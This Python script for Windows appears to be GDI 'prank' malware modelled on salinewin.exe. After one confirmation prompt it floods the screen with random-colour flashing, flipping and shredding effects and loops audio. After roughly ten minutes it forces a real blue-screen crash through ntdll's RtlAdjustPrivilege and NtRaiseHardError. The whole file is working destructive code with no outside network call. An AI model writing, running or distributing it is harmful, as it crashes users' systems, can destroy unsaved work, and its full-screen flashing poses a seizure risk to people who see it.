import ctypes
from ctypes import wintypes
import random
import time
import sys
import os
import math

# Windows API Setup
user32 = ctypes.windll.user32
gdi32 = ctypes.windll.gdi32
kernel32 = ctypes.windll.kernel32
mci = ctypes.windll.winmm 
ntdll = ctypes.windll.ntdll # Required for the real BSOD

DOWNLOADS_PATH = os.path.join(os.path.expanduser("~"), "Downloads")

SOUND_FILES = {
    1: "salinewin.exe-1-made-with-Voicemod.mp3",
    2: "salinewin.exe-2-made-with-Voicemod.mp3",
    3: "salinewin.exe-3-made-with-Voicemod.mp3",
    4: "salinewin.exe-4-made-with-Voicemod.mp3",
    6: "salinewin.exe-6-(this-is-fire,-trust-me!!)-made-with-Voicemod.mp3",
    7: "salinewin.exe-7-made-with-Voicemod.mp3",
    8: "salinewin.exe-8-made-with-Voicemod.mp3",
    9: "salinewin.exe-9-(fire-warning)-made-with-Voicemod.mp3"
}

def trigger_real_bsod():
    """Triggers a real Windows BSOD and restarts the computer."""
    print("!!! CRITICAL SYSTEM FAILURE INITIATED !!!")
    # Enable the shutdown privilege
    enabled = ctypes.c_bool()
    ntdll.RtlAdjustPrivilege(19, True, False, ctypes.byref(enabled))
    
    # Trigger the Hard Error (BSOD Code: 0xDEADDEAD or similar)
    response = ctypes.c_ulong()
    ntdll.NtRaiseHardError(0xC0000022, 0, 0, None, 6, ctypes.byref(response))

def stop_all_audio():
    for i in SOUND_FILES:
        mci.mciSendStringW(f"close glitch_{i}", None, 0, 0)

def play_mp3_loop(index):
    stop_all_audio()
    if index in SOUND_FILES:
        file_path = os.path.join(DOWNLOADS_PATH, SOUND_FILES[index])
        if os.path.exists(file_path):
            alias = f"glitch_{index}"
            mci.mciSendStringW(f"open \"{file_path}\" type mpegvideo alias {alias}", None, 0, 0)
            mci.mciSendStringW(f"play {alias} repeat", None, 0, 0)

def show_message(title, text):
    return user32.MessageBoxW(0, text, title, 4 | 48)

def apply_dynamic_effect(hdc, sw, sh, v11_val, rotation_only=False):
    if rotation_only:
        size = random.randint(300, sw)
        rx, ry = random.randint(0, sw-size), random.randint(0, sh-size)
        pts = (wintypes.POINT * 3)(wintypes.POINT(rx+size, ry), wintypes.POINT(rx+size, ry+size), wintypes.POINT(rx, ry))
        gdi32.PlgBlt(hdc, ctypes.byref(pts), hdc, rx, ry, size, size, 0, 0, 0)
        return

    mode = random.randint(1, 10)
    if mode == 1: # FLASHING LIGHTS
        brush = gdi32.CreateSolidBrush(random.randint(0, 0xFFFFFF))
        rect = wintypes.RECT(0, 0, sw, sh)
        user32.FillRect(hdc, ctypes.byref(rect), brush)
        gdi32.DeleteObject(brush)
    elif mode == 2: # SCREEN FLIPPING
        fw, fh = random.choice([sw, -sw]), random.choice([sh, -sh])
        gdi32.StretchBlt(hdc, 0 if fw > 0 else sw, 0 if fh > 0 else sh, fw, fh, hdc, 0, 0, sw, sh, 0xCC0020)
    elif mode == 3: # PIXEL SHREDDER
        for _ in range(5):
            h = random.randint(10, 100)
            y = random.randint(0, sh)
            gdi32.BitBlt(hdc, v11_val, y, sw, h, hdc, 0, y, 0xCC0020)
    else: # JITTER / OTHER EFFECTS
        gdi32.BitBlt(hdc, random.randint(-20, 20), random.randint(-20, 20), sw, sh, hdc, 0, 0, 0xCC0020)

def system_nuke_v2_final():
    if show_message("Nuke Protocol", "Physics V11, Mutation Engine, and System Restart active. Execute?") != 6: 
        sys.exit()

    hWnd = kernel32.GetConsoleWindow()
    if hWnd: user32.ShowWindow(hWnd, 6)
    
    sw, sh = user32.GetSystemMetrics(0), user32.GetSystemMetrics(1)
    current_stage = 0
    start_time = time.time()
    cycle_count = 0
    MAX_CYCLES = 20 # The BSOD will trigger after 20 stage changes (approx 10 mins)

    play_mp3_loop(1)

    try:
        while True:
            now = time.time()
            v11_physics = int(math.sin(now * 8) * 35)
            
            if now - start_time > 30: # 30 Second Stage Limit
                cycle_count += 1
                if cycle_count >= MAX_CYCLES:
                    stop_all_audio()
                    trigger_real_bsod()
                    break

                current_stage = random.choice([0, 1, 2, 3, 6, 7, 10, 14, 15, 17])
                start_time = now
                stage_audio = {0:1, 1:2, 2:3, 3:4, 6:6, 7:8, 10:6, 14:7, 17:9}
                play_mp3_loop(stage_audio.get(current_stage, 2))

            hdc = user32.GetDC(0)
            if current_stage in [3, 10]:
                apply_dynamic_effect(hdc, sw, sh, v11_physics, rotation_only=True)
            else:
                apply_dynamic_effect(hdc, sw, sh, v11_physics, rotation_only=False)
            
            user32.ReleaseDC(0, hdc)
            time.sleep(0.01)

    except KeyboardInterrupt:
        stop_all_audio()
        user32.InvalidateRect(0, None, True)
        sys.exit()

if __name__ == "__main__":
    system_nuke_v2_final()